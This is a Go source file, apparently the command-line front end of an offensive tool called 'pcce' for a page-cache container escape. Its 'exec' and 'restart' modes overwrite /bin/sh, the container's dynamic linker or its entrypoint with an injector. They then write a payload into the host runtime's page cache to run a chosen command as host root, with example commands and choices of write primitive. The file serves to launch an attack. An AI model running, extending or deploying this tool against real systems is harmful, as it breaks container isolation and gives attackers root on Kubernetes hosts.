// Package escape contains the escape command group and its modes.
package escape

import (
	"context"
	"fmt"
	"path/filepath"
	"strings"
	"time"

	"github.com/spf13/cobra"

	"page-cache-container-escape/internal/cmdutil"
	"page-cache-container-escape/internal/core"
	"page-cache-container-escape/internal/engine"
)

func NewEscapeCmd(rt *cmdutil.Runtime) *cobra.Command {
	cmd := &cobra.Command{
		Use:   "escape",
		Short: "Execute a page-cache container escape",
		Long: "Escape the container by writing a payload into the host runtime's page cache.\n\n" +
			"Choose a mode (exec or restart) and optionally a page-cache write primitive.",
	}
	cmd.AddCommand(NewExecCommand(rt, false))
	cmd.AddCommand(NewRestartCommand(rt, false, false))
	return cmd
}

func runMode(ctx context.Context, rt *cmdutil.Runtime, modeName string, req core.EscapeRequest) error {
	mode, ok := rt.App.Modes.Get(modeName)
	if !ok {
		return core.UsageError(fmt.Sprintf("escape mode %q is not registered", modeName), "")
	}
	report, err := mode.Execute(ctx, req, rt.App.Primitives)
	return rt.RenderResult(report, err)
}

type ExecOptions struct {
	Primitive string
	Cmd       string
	Target    string
	Timeout   time.Duration
	NoRestore bool
	ViaLinker bool
}

func NewExecCommand(rt *cmdutil.Runtime, legacyHidden bool) *cobra.Command {
	opts := &ExecOptions{}
	cmd := &cobra.Command{
		Use:   "exec",
		Short: "Overwrite an exec target and capture the host runtime on exec",
		Long: "Patch an exec target (default /bin/sh) with the /proc/self/exe shebang,\n" +
			"wait for a host runtime process to enter the container, and overwrite that\n" +
			"runtime's page cache with the host payload.",
		Example: "  pcce escape exec --cmd 'id > /tmp/pwned'\n" +
			"  pcce escape exec --primitive dirtywrap --cmd 'id > /tmp/pwned' --timeout 60s",
		Args: cobra.NoArgs,
		RunE: func(cmd *cobra.Command, args []string) error {
			if err := opts.Validate(rt); err != nil {
				return err
			}
			req := core.EscapeRequest{
				Mode:        "exec",
				Primitive:   cmdutil.NormalizePrimitive(opts.Primitive),
				Command:     opts.Cmd,
				Target:      opts.Target,
				AutoRestore: !opts.NoRestore,
				Timeout:     opts.Timeout,
				DryRun:      rt.Global.DryRun,
				ViaLinker:   opts.ViaLinker,
			}
			return runMode(cmd.Context(), rt, "exec", req)
		},
	}
	cmd.Flags().StringVarP(&opts.Cmd, "cmd", "c", "", "command to execute as host root (required)")
	cmd.Flags().StringVarP(&opts.Target, "target", "t", "/bin/sh", "exec target to overwrite")
	cmd.Flags().StringVar(&opts.Primitive, "primitive", "auto", "page-cache write primitive: auto, copyfail, or dirtywrap")
	cmd.Flags().DurationVar(&opts.Timeout, "timeout", 0, "timeout waiting for runtime process (0 waits indefinitely)")
	cmd.Flags().BoolVar(&opts.NoRestore, "no-restore", false, "do not auto-restore page cache after payload")
	cmd.Flags().BoolVar(&opts.ViaLinker, "via-linker", false, "patch container dynamic linker with injector and trigger via runtime exec instead of capturing runtime directly")
	if legacyHidden {
		cmd.Hidden = true
	}
	return cmd
}

func (o *ExecOptions) Validate(rt *cmdutil.Runtime) error {
	if strings.TrimSpace(o.Cmd) == "" {
		return core.UsageError("--cmd is required for exec mode", "pcce escape exec --cmd 'id > /tmp/pwned'")
	}
	if o.Timeout < 0 {
		return core.UsageError("--timeout cannot be negative", "use 0 to wait indefinitely")
	}
	if err := cmdutil.ValidatePrimitive(rt.App.Primitives, o.Primitive); err != nil {
		return err
	}
	return nil
}

type RestartOptions struct {
	Primitive     string
	Cmd           string
	PID           int
	RestartTarget string
	Timeout       time.Duration
	NoRestore     bool
	Preflight     bool
}

func NewRestartCommand(rt *cmdutil.Runtime, legacyHidden bool, withPreflightFlag bool) *cobra.Command {
	opts := &RestartOptions{}
	cmd := &cobra.Command{
		Use:   "restart",
		Short: "Patch the dynamic linker and entrypoint, then stop the container",
		Long: "Overwrite the container dynamic linker with the injector, patch the\n" +
			"entrypoint with the /proc/self/exe shebang, and stop PID 1 so kubelet\n" +
			"restarts the container and runs the injector chain.",
		Example: "  pcce escape restart --cmd 'id > /tmp/pwned'\n" +
			"  pcce escape restart --primitive dirtywrap --cmd 'id > /tmp/pwned'",
		Args: cobra.NoArgs,
		RunE: func(cmd *cobra.Command, args []string) error {
			if opts.Preflight {
				return runRestartPreflight(cmd.Context(), rt, opts)
			}
			if err := opts.Validate(rt, false); err != nil {
				return err
			}
			req := core.EscapeRequest{
				Mode:          "restart",
				Primitive:     cmdutil.NormalizePrimitive(opts.Primitive),
				Command:       opts.Cmd,
				PID:           opts.PID,
				RestartTarget: opts.RestartTarget,
				AutoRestore:   !opts.NoRestore,
				Timeout:       opts.Timeout,
				DryRun:        rt.Global.DryRun,
			}
			return runMode(cmd.Context(), rt, "restart", req)
		},
	}
	cmd.Flags().StringVarP(&opts.Cmd, "cmd", "c", "", "command to execute as host root (required)")
	cmd.Flags().StringVar(&opts.Primitive, "primitive", "auto", "page-cache write primitive: auto, copyfail, or dirtywrap")
	cmd.Flags().IntVar(&opts.PID, "pid", 1, "container PID to patch and stop")
	cmd.Flags().StringVar(&opts.RestartTarget, "restart-target", "", "restart shebang target override")
	cmd.Flags().DurationVar(&opts.Timeout, "timeout", 30*time.Second, "timeout waiting for container exit")
	cmd.Flags().BoolVar(&opts.NoRestore, "no-restore", false, "do not auto-restore page cache after payload")
	if withPreflightFlag {
		cmd.Flags().BoolVar(&opts.Preflight, "preflight", false, "run preflight checks without writing page cache")
	}
	if legacyHidden {
		cmd.Hidden = true
	}
	return cmd
}

func (o *RestartOptions) Validate(rt *cmdutil.Runtime, allowEmptyCmd bool) error {
	if strings.TrimSpace(o.Cmd) == "" && !allowEmptyCmd {
		return core.UsageError("--cmd is required for restart mode", "pcce escape restart --cmd 'id > /tmp/pwned'")
	}
	if o.PID <= 0 {
		return core.UsageError("--pid must be positive", "")
	}
	if o.Timeout < 0 {
		return core.UsageError("--timeout cannot be negative", "")
	}
	if o.RestartTarget != "" && !filepath.IsAbs(o.RestartTarget) {
		return core.UsageError("--restart-target must be an absolute path", "")
	}
	if err := cmdutil.ValidatePrimitive(rt.App.Primitives, o.Primitive); err != nil {
		return err
	}
	return nil
}

func runRestartPreflight(ctx context.Context, rt *cmdutil.Runtime, opts *RestartOptions) error {
	if err := opts.Validate(rt, true); err != nil {
		return err
	}
	cmd := opts.Cmd
	if strings.TrimSpace(cmd) == "" {
		cmd = "true"
	}
	report, err := engine.RunPreflight(ctx, rt.App.Primitives, engine.PreflightOptions{
		Mode:          "restart",
		Primitive:     opts.Primitive,
		Command:       cmd,
		PID:           opts.PID,
		RestartTarget: opts.RestartTarget,
		AutoRestore:   !opts.NoRestore,
	})
	return rt.RenderResult(report, err)
}
